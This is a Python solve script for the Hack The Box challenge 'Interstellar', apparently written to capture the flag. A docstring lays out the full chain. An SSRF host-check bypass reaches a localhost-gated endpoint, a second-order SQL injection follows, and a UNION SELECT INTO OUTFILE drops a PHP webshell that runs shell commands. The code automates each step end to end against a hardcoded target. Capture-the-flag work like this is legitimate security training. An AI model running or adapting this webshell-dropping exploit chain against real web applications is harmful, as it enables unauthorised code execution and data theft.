#!/usr/bin/env python3
"""
Interstellar (HTB) — full chain URL -> flag.   ~solved, see solve-log.md

Chain (EXECUTED via a GATED localhost pivot):
  1. register + login          -> PHPSESSID bound to a valid users.id
  2. SSRF in communicate.php   -> guard is filter_var(url) + preg_match('/motherland\\.com$/',
     parse_url(url)['host']); only the host is handed to curl (CURLOPT_URL=host).
     Payload url=0://127.0.0.1:80,motherland.com:/
        parse_url host = "127.0.0.1:80,motherland.com"  -> suffix regex MATCHES
        curl gets a bare host, defaults http://, dials the LEADING 127.0.0.1
     The fetch forwards our session cookie + http_build_query(data[]) as the POST body.
  3. body data[action]=edit & data[new_name]=<payload> hits index.php?action=edit,
     which is REMOTE_ADDR==127.0.0.1 gated -> calls editName. Unlike register (which
     filters name to [a-zA-Z0-9]), editName sets `name` UNFILTERED => 2nd-order SQLi.
  4. GET / -> CALL searchUser(name): the proc builds SQL by CONCAT+PREPARE+EXECUTE, so
     `' UNION SELECT <php_hex>,2,3,4,5 INTO OUTFILE '/var/www/html/x.php'-- -` drops a
     webshell. RCE is mandatory: the flag file has a random name (/<rand-hex>_flag.txt).

Usage: interstellar.py [http://host:port]
"""
import sys, time, random, string, requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://154.57.164.77:32118").rstrip("/")
if not BASE.startswith("http"):
    BASE = "http://" + BASE

SSRF_URL = "0://127.0.0.1:80,motherland.com:/"


def rnd(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def main():
    t0 = time.monotonic()
    s = requests.Session()
    user, pw = "pwn" + rnd(), "pw" + rnd()

    # 1. register + login
    s.post(f"{BASE}/register.php",
           data={"name": "hacker", "username": user, "password": pw})
    s.post(f"{BASE}/login.php",
           data={"username": user, "password": pw}, allow_redirects=False)
    print(f"[+] session as {user}: {s.cookies.get('PHPSESSID')}")

    # 2+3. INTO OUTFILE webshell payload, planted via SSRF->editName (localhost-only)
    shell_hex = "0x" + b"<?php system($_GET[0]);?>".hex()
    fn = "s" + rnd(6) + ".php"
    payload = (f"' UNION SELECT {shell_hex},2,3,4,5 "
               f"INTO OUTFILE '/var/www/html/{fn}'-- -")
    s.post(f"{BASE}/communicate.php", data={
        "url": SSRF_URL,
        "data[action]": "edit",
        "data[new_name]": payload,
    })
    print("[+] injected name set via SSRF->editName")

    # trigger second-order SQLi (searchUser) which writes the webshell
    s.get(f"{BASE}/index.php")
    print(f"[+] triggered searchUser -> dropped {fn}")

    # 4. RCE: read the randomly-named flag file
    r = s.get(f"{BASE}/{fn}", params={"0": "cat /*_flag.txt"})
    flag = next((ln.split("\t")[0].strip() for ln in r.text.splitlines() if "HTB{" in ln), None)
    if flag:
        print(f"\n[+] FLAG: {flag}")
    else:
        print("[-] flag not found; webshell response:\n", r.text[:500])
    print(f"[*] solve.py runtime: {time.monotonic() - t0:.1f}s")


if __name__ == "__main__":
    main()
